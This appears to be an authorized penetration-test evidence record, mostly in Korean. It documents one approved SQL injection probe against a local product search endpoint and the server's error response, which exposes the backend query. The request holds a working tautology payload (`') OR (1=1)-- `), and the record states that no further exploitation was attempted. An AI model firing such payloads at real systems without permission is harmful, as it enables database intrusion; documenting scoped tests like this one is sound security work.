# SESSION-006 product search SQL injection evidence

- 시각: `2026-11-12T15:45:26Z`
- 자산: `http://localhost:3000/rest/products/search`
- 승인: `docs/decisions/approval-sqli-search-001.md`
- 도구: Burp MCP HTTP/1.1
- active request: request 18 / 120
- 개인정보·credential·write: 없음

## 승인된 요청

```http
GET /rest/products/search?q=bbmkr_7Qx91%27%29%20OR%20%281%3D1%29--%20 HTTP/1.1
Host: localhost:3000
Accept: application/json
Connection: close
```

## 응답

```http
HTTP/1.1 500 Internal Server Error
Content-Type: application/json; charset=utf-8
```

응답의 핵심 필드:

```json
{
  "error": {
    "message": "SQLITE_ERROR: incomplete input",
    "code": "SQLITE_ERROR",
    "sql": "SELECT * FROM Products WHERE ((name LIKE '%bbmkr_7Qx91') OR (1=1)-- %' OR description LIKE ..."
  }
}
```

서버가 반환한 SQL문에서 입력한 quote, closing parenthesis, `OR (1=1)` 및 comment token이 query structure에 직접 결합된 것이 관찰됐다. 이는 syntax error만으로 추론한 것이 아니라 untrusted input이 SQL code context에 삽입된 직접 증거다.

## 제한과 중단

- 승인된 요청은 1회였고 재시도하지 않았다.
- row 반환, UNION, schema enumeration, time delay, file access, stacked query, write 또는 authentication bypass를 시도하지 않았다.
- 검증된 영향은 SQL query structure 변경, database error 유발, backend SQL문 노출이다.
- 더 넓은 confidentiality/integrity 영향은 가능하지만 미검증이다.
